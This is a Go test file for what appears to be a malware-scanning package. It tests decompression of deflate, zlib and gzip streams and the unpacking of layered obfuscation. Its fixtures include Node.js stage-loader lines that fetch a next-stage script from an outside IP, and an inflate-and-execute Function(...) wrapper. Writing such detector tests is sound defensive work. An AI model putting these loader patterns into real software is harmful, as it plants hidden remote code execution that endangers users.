package shell

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"encoding/base64"
	"errors"
	"io"
	"slices"
	"strings"
	"testing"
)

func compress(kind string, b []byte) []byte {
	var out bytes.Buffer
	var w io.WriteCloser
	switch kind {
	case "zlib":
		w = zlib.NewWriter(&out)
	case "gzip":
		w = gzip.NewWriter(&out)
	default:
		w, _ = flate.NewWriter(&out, flate.BestCompression)
	}
	w.Write(b)
	w.Close()
	return out.Bytes()
}

// Inflate decodes raw deflate, zlib and gzip with a bound; InflateAny finds the kind; a stream cut
// short gives what came before the cut.
func TestInflate(t *testing.T) {
	text := []byte(strings.Repeat("require('https').get('http://203.0.113.45/s2.js');\n", 40))
	for _, kind := range []string{"raw", "zlib", "gzip"} {
		z := compress(kind, text)
		if out, err := Inflate(z, kind, 1<<20); err != nil || !bytes.Equal(out, text) {
			t.Errorf("%s: %d bytes, %v", kind, len(out), err)
		}
		if out, err := InflateAny(z, 1<<20); err != nil || !bytes.Equal(out, text) {
			t.Errorf("%s, any: %d bytes, %v", kind, len(out), err)
		}
		if out, err := Inflate(z, kind, 100); !errors.Is(err, ErrInflateLong) || !bytes.Equal(out, text[:100]) {
			t.Errorf("%s, bound: %d bytes, %v", kind, len(out), err)
		}
		if out, err := Inflate(z[:len(z)/2], kind, 1<<20); !errors.Is(err, io.ErrUnexpectedEOF) || !bytes.HasPrefix(text, out) {
			t.Errorf("%s, cut: %d bytes, %v", kind, len(out), err)
		}
	}
	if _, err := Inflate([]byte("not zlib"), "zlib", 1<<20); !errors.Is(err, zlib.ErrHeader) {
		t.Errorf("header: %v", err)
	}
	if _, err := Inflate(nil, "raw", 1<<20); !errors.Is(err, io.ErrUnexpectedEOF) {
		t.Errorf("empty: %v", err)
	}
	if s, ok := InflatedText(compress("raw", text)); !ok || s != string(text) {
		t.Errorf("text: %v %q", ok, s)
	}
	if _, ok := InflatedText(compress("raw", bytes.Repeat([]byte{0, 1, 2, 0xff}, 64))); ok {
		t.Error("binary is text")
	}
	if _, ok := InflatedText([]byte("plain text, no stream")); ok {
		t.Error("plain text inflates")
	}
}

// A stage deflated before its base64 (raw, zlib or gzip; either alphabet) is a decoded layer. The
// inflates of one call make at most inflateBudget bytes: past runs that inflate to binary, a later
// stream is not read.
func TestDecodeLayersInflate(t *testing.T) {
	stage := "require('https').get('http://198.51.100.61:8080/next.js')"
	for _, kind := range []string{"raw", "zlib", "gzip"} {
		for _, enc := range []*base64.Encoding{base64.RawURLEncoding, base64.StdEncoding} {
			in := `Function(zlib.inflateRawSync(Buffer.from("` + enc.EncodeToString(compress(kind, []byte(stage))) + `","base64url")).toString())()`
			if l := DecodeLayers(in, 3); !slices.Contains(l, stage) {
				t.Errorf("%s: layers %q", kind, l)
			}
		}
	}
	bomb := base64.StdEncoding.EncodeToString(compress("raw", make([]byte, layerMax)))
	tail := " " + base64.StdEncoding.EncodeToString(compress("raw", []byte(stage)))
	if l := DecodeLayers(strings.Repeat(bomb+" ", 3)+tail, 1); !slices.Contains(l, stage) {
		t.Errorf("within the budget: %q", l)
	}
	if l := DecodeLayers(strings.Repeat(bomb+" ", inflateBudget/layerMax)+tail, 1); len(l) != 0 {
		t.Errorf("past the budget: %q", l)
	}
}
